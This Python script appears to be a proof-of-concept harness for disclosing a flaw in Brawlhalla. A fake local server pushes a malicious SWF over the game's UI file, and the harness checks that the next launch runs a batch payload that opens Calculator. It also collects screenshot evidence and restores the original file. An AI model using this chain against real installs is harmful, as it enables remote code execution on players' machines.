import argparse
import hashlib
import json
import os
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
PUB = r'C:\Users\Public'
MARKER = os.path.join(PUB, 'bh_swf_marker.txt')
EXECLOG = os.path.join(PUB, 'bh_swf_exec.txt')
BAT = os.path.join(PUB, 'bh_swf_payload.bat')

DEFAULT_GAME = r'C:\Program Files (x86)\Steam\steamapps\common\Brawlhalla'

SHOT_PS = r'''
param([string]$Out, [string]$TitleMatch)
Add-Type -AssemblyName System.Drawing
Add-Type -AssemblyName System.Windows.Forms
Add-Type @"
using System;using System.Text;using System.Runtime.InteropServices;
public class W {
  public delegate bool CB(IntPtr h, IntPtr l);
  [DllImport("user32.dll")] public static extern bool EnumWindows(CB cb, IntPtr l);
  [DllImport("user32.dll", CharSet=CharSet.Unicode)] public static extern int GetWindowTextW(IntPtr h, StringBuilder sb, int max);
  [DllImport("user32.dll")] public static extern bool IsWindowVisible(IntPtr h);
  [DllImport("user32.dll")] public static extern bool SetForegroundWindow(IntPtr h);
  [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int cmd);
}
"@
$script:found = [IntPtr]::Zero
$cb = [W+CB]{
  param($h, $l)
  if (-not [W]::IsWindowVisible($h)) { return $true }
  $sb = New-Object System.Text.StringBuilder 512
  [W]::GetWindowTextW($h, $sb, 512) | Out-Null
  $t = $sb.ToString()
  if ($t -ne '' -and $t.ToLower().Contains($TitleMatch.ToLower())) { $script:found = $h; return $false }
  return $true
}
[W]::EnumWindows($cb, [IntPtr]::Zero) | Out-Null
if ($script:found -ne [IntPtr]::Zero) {
  [W]::ShowWindow($script:found, 9) | Out-Null
  [W]::SetForegroundWindow($script:found) | Out-Null
  Start-Sleep -Milliseconds 900
}
$v = [System.Windows.Forms.SystemInformation]::VirtualScreen
$bmp = New-Object System.Drawing.Bitmap $v.Width, $v.Height
$g = [System.Drawing.Graphics]::FromImage($bmp)
$g.CopyFromScreen($v.Left, $v.Top, 0, 0, $bmp.Size)
$bmp.Save($Out, [System.Drawing.Imaging.ImageFormat]::Png)
$g.Dispose(); $bmp.Dispose()
'''


def log(msg):
    print('[%s] %s' % (time.strftime('%H:%M:%S'), msg), flush=True)


def sha256(path):
    h = hashlib.sha256()
    with open(path, 'rb') as fh:
        for chunk in iter(lambda: fh.read(1 << 20), b''):
            h.update(chunk)
    return h.hexdigest()


def wait_port(host, port, timeout=10.0):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with socket_connect(host, port):
                return True
        except OSError:
            time.sleep(0.2)
    return False


def socket_connect(host, port):
    import socket
    return socket.create_connection((host, port), 0.4)


def kill_all(names):
    for name in names:
        subprocess.run(['taskkill', '/F', '/IM', name],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def find_calc():
    """Tasklist-based; the UWP Calculator window is owned by ApplicationFrameHost,
    so the CalculatorApp process often reports an empty MainWindowTitle."""
    out = subprocess.run(['tasklist', '/FO', 'CSV', '/NH'],
                         capture_output=True, text=True).stdout
    rows = []
    for line in out.splitlines():
        parts = [p.strip().strip('"') for p in line.split('","')]
        if len(parts) < 2:
            continue
        name = parts[0].strip('"')
        if name.lower() in ('calc.exe', 'calculatorapp.exe', 'calculator.exe'):
            rows.append({'Name': name, 'Id': parts[1].strip('"')})
    return rows


def snapshot(path, title='Calculator'):
    ps1 = os.path.join(os.path.dirname(path), '_shot.ps1')
    with open(ps1, 'w', encoding='utf-8') as fh:
        fh.write(SHOT_PS)
    subprocess.run(['powershell', '-NoProfile', '-ExecutionPolicy', 'Bypass',
                    '-File', ps1, '-Out', path, '-TitleMatch', title],
                   capture_output=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--game', default=DEFAULT_GAME)
    ap.add_argument('--target', default='UI_1.swf')
    ap.add_argument('--payload', default=os.path.join(HERE, 'payload', 'evil.swf'))
    ap.add_argument('--evidence', default=os.path.join(HERE, '..', 'evidence'))
    ap.add_argument('--port', type=int, default=23001)
    ap.add_argument('--http-port', type=int, default=8080)
    ap.add_argument('--no-screenshot', action='store_true')
    a = ap.parse_args()

    game = os.path.abspath(a.game)
    exe = os.path.join(game, 'Brawlhalla.exe')
    target = os.path.join(game, a.target)
    payload = os.path.abspath(a.payload)
    ev = os.path.abspath(a.evidence)
    backup_dir = os.path.join(ev, 'backup')
    os.makedirs(backup_dir, exist_ok=True)

    for p in (exe, target, payload):
        if not os.path.isfile(p):
            log('missing file: %s' % p)
            return 2

    stamp = time.strftime('%Y%m%d_%H%M%S')
    run_dir = os.path.join(ev, 'run_' + stamp)
    os.makedirs(run_dir, exist_ok=True)
    logpath = os.path.join(run_dir, 'demo.log')

    class Tee:
        def write(self, s):
            sys.__stdout__.write(s)
            with open(logpath, 'a', encoding='utf-8') as fh:
                fh.write(s)

        def flush(self):
            sys.__stdout__.flush()

    sys.stdout = Tee()

    result = {'started': time.strftime('%Y-%m-%dT%H:%M:%S'), 'game': game,
              'target': target, 'payload': payload, 'phases': {}}
    host = None
    try:
        kill_all(['Brawlhalla.exe', 'calc.exe', 'CalculatorApp.exe'])
        time.sleep(1)

        original_hash = sha256(target)
        backup = os.path.join(backup_dir, os.path.basename(target) + '.orig')
        if not os.path.exists(backup):
            with open(target, 'rb') as src, open(backup, 'wb') as dst:
                dst.write(src.read())
            log('backup: %s (sha256 %s)' % (backup, original_hash))
        else:
            log('backup already present: %s' % backup)

        payload_hash = sha256(payload)
        log('payload %s sha256 %s' % (payload, payload_hash))

        # ---------------- phase 1: server pushes the manifest ----------------
        log('--- phase 1: fake user server, client joins with -h/-p ---')
        hostlog = os.path.join(run_dir, 'host.log')
        host = subprocess.Popen([sys.executable, os.path.join(HERE, 'bh_host.py'),
                                 '--target', target,
                                 '--payload', payload,
                                 '--port', str(a.port),
                                 '--http-port', str(a.http_port),
                                 '--log', hostlog],
                                cwd=run_dir)
        if not (wait_port('127.0.0.1', a.port) and wait_port('127.0.0.1', a.http_port)):
            log('host did not come up')
            return 3

        env = dict(os.environ, SteamAppId='291550', SteamGameId='291550')
        t0 = time.time()
        game1 = subprocess.Popen([exe, '-h', '127.0.0.1', '-p', str(a.port)],
                                 cwd=game, env=env)
        replaced = False
        while time.time() - t0 < 75:
            time.sleep(0.5)
            if os.path.isfile(target) and sha256(target) == payload_hash:
                replaced = True
                break
        phase1 = {'seconds_to_replace': round(time.time() - t0, 1),
                  'target_replaced': replaced,
                  'target_hash_after': sha256(target) if os.path.isfile(target) else None}
        log('phase1: %s' % json.dumps(phase1))
        kill_all(['Brawlhalla.exe'])
        try:
            game1.wait(timeout=10)
        except subprocess.TimeoutExpired:
            game1.kill()
        result['phases']['push'] = phase1
        if not replaced:
            log('phase 1 failed: target not replaced')
            return 4

        # ---------------- phase 2: next launch runs it -----------------------
        log('--- phase 2: relaunch the game, replaced SWF executes ---')
        for p in (MARKER, EXECLOG, BAT):
            if os.path.exists(p):
                os.remove(p)
        t0 = time.time()
        game2 = subprocess.Popen([exe, '-forceoffline'], cwd=game, env=env)
        executed = False
        while time.time() - t0 < 60:
            time.sleep(0.5)
            if os.path.exists(EXECLOG):
                executed = True
                break
        t_exec = round(time.time() - t0, 1)

        # calc is launched by the batch; give it time to come up and draw its window
        calc = []
        t_calc = None
        if executed:
            end = time.time() + 25
            while time.time() < end:
                got = find_calc()
                if got:
                    calc = got
                    t_calc = round(time.time() - t0, 1)
                    break
                time.sleep(0.4)
            if calc:
                # let the UWP frame host create the window, then re-read
                time.sleep(2.5)
                calc = find_calc() or calc
        shot = None
        if calc and not a.no_screenshot:
            shot = os.path.join(run_dir, 'calc_window.png')
            snapshot(shot)
            if os.path.exists(shot):
                log('screenshot: %s' % shot)
            else:
                log('screenshot failed (continuing)')
                shot = None

        phase2 = {'seconds_to_exec': t_exec,
                  'seconds_to_calc': t_calc,
                  'marker': os.path.exists(MARKER),
                  'exec_log': os.path.exists(EXECLOG),
                  'calc': calc,
                  'screenshot': shot}
        log('phase2: %s' % json.dumps(phase2, default=str))
        if os.path.exists(MARKER):
            phase2['marker_text'] = open(MARKER, encoding='utf-8', errors='replace').read()
        if os.path.exists(EXECLOG):
            phase2['exec_text'] = open(EXECLOG, encoding='utf-8', errors='replace').read()
        if os.path.exists(BAT):
            phase2['bat_text'] = open(BAT, encoding='utf-8', errors='replace').read()

        time.sleep(2)
        kill_all(['Brawlhalla.exe', 'calc.exe', 'CalculatorApp.exe'])
        try:
            game2.wait(timeout=10)
        except subprocess.TimeoutExpired:
            game2.kill()
        result['phases']['exec'] = phase2
        if not executed:
            log('phase 2 failed: payload did not execute')
            return 5
        if not calc:
            log('phase 2: payload ran but calc was not observed')
            return 6

        # copy the artifacts into the evidence dir before cleanup
        for p in (MARKER, EXECLOG, BAT):
            if os.path.exists(p):
                with open(p, 'rb') as src:
                    data = src.read()
                with open(os.path.join(run_dir, os.path.basename(p)), 'wb') as dst:
                    dst.write(data)
        return 0
    finally:
        if host is not None:
            host.terminate()
            try:
                host.wait(timeout=5)
            except subprocess.TimeoutExpired:
                host.kill()
        kill_all(['Brawlhalla.exe', 'calc.exe', 'CalculatorApp.exe'])

        backup = os.path.join(backup_dir, os.path.basename(target) + '.orig')
        if os.path.exists(backup):
            with open(backup, 'rb') as src:
                data = src.read()
            with open(target, 'wb') as dst:
                dst.write(data)
            restored = sha256(target)
            result['restored_sha256'] = restored
            result['original_sha256'] = sha256(backup)
            result['restored_ok'] = restored == result['original_sha256']
            log('restored %s sha256 %s ok=%s' % (target, restored, result['restored_ok']))

        for p in (MARKER, EXECLOG, BAT, os.path.join(PUB, 'bh_swf_error.txt')):
            try:
                os.remove(p)
            except OSError:
                pass

        result['finished'] = time.strftime('%Y-%m-%dT%H:%M:%S')
        with open(os.path.join(run_dir, 'demo_result.json'), 'w', encoding='utf-8') as fh:
            json.dump(result, fh, indent=2, default=str)
        summary = {k: v for k, v in result.items() if k != 'phases'}
        log('result: %s' % json.dumps(summary, default=str))
        sys.stdout = sys.__stdout__


if __name__ == '__main__':
    sys.exit(main())


